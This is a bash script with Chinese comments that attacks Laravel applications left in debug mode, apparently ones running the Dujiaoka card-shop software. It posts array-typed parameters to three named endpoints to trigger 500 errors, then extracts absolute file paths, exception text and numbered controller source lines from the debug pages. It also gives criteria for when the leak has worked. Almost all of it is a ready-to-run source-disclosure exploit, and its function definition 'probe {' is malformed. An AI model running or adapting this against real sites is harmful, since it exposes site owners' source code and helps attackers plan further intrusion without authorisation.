#!/usr/bin/env bash
# laravel_debug_array_param_source_leak.sh —— Laravel APP_DEBUG 未关时，用数组型参数触发 500 并把控制器源码导出来
# 用法: ./laravel_debug_array_param_source_leak.sh http://<TARGET>:<PORT> [路由前缀, 默认 /user/api]
# 只读、无需凭据；每个接口单发，别并发。
set -u
BASE="${1:?usage: $0 http://TARGET:PORT [/user/api]}"
PREFIX="${2:-/user/api}"
OUT="./laravel_srcleak_$(echo "$BASE" | tr -c 'A-Za-z0-9' '_')"
mkdir -p "$OUT"

# - 0) 框架 / debug 判据 -
echo "[*] 0) 判 Laravel 与 debug"
curl -s -i -m 20 "$BASE/" -o "$OUT/root.txt"
grep -qiE 'Illuminate\\\\|Whoops|Ignition|ErrorException' "$OUT/root.txt" && echo " [hit] Laravel 错误页特征" || echo " [miss] 未见 Laravel 错误页（继续，业务接口可能是 JSON 模式）"
grep -qi 'set-cookie' "$OUT/root.txt" && echo " [hint] 有 Set-Cookie，看 XSRF-TOKEN/*_session 佐证 Laravel"

# - 1) 硬打三个已知独角数卡用户侧接口（数组型参数） -
probe { # $1=name $2=path $3=body
 echo "[*] $1 POST $PREFIX$2 body=$3"
 curl -s -i -m 20 -X POST "$BASE$PREFIX$2" \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data "$3" -o "$OUT/$1.html"
 local code; code=$(head -1 "$OUT/$1.html" | awk '{print $2}')
 echo " HTTP $code"
 grep -oE 'in file /[^ ]+\.php on line [0-9]+' "$OUT/$1.html" | head -3 | sed 's/^/ /'
 grep -oE '(ErrorException|[A-Za-z\\\\]+Exception|[A-Za-z0-9\\\\]+Error): [^<]{0,160}' "$OUT/$1.html" | head -3 | sed 's/^/ /'
}

probe query /index/query 'keywords[]=1&page=1&limit=10'
probe secret /index/secret 'orderId[]=AAAAAAAAAAAAAAAA'
probe trade /order/trade 'commodity_id=1&num=1&pay_id=1&email[]=test@example.com'
# 其它可换字段名（命中哪个就说明它被强转成字符串）：
# keywords/orderId/tradeNo/email/captcha/password/account/page/limit/commodity_id/pay_id
# 形态：curl -s -X POST "$BASE$PREFIX/index/query" -d 'keywords[]=1'

# - 2) 从错误页里把「行号 -> 源码行」抽出来 -
echo "[*] 2) 抽取源码片段（反转义 + 行号->代码）"
for f in "$OUT"/*.html; do
 echo "- $f"
 sed 's/&#96;/`/g; s/&quot;/"/g; s/&lt;/</g; s/&gt;/>/g; s/&amp;/\&/g' "$f" \
 | grep -oE '"[0-9]{2,4}":"[^"\\]{0,300}' \
 | sort -u -t: -k1,1n | head -200
done
# 判据：出现 "357":" $keywords = trim((string)$request->input('keywords', ''));" 这类键值对
# 即代表已把该方法体整段读回；配合 "in file ... on line N" 的 N 定位方法边界补读上下行

echo "[*] 结论口径"
echo " 成立: 500 + (in file 绝对路径 on line N) + 行号->源码片段三者同时出现"
echo " 不成立: 500 仅通用错误页 / 200 业务错误 -> debug 已关或字段未命中，换字段或收手"
echo " 原始响应: $OUT/*.html"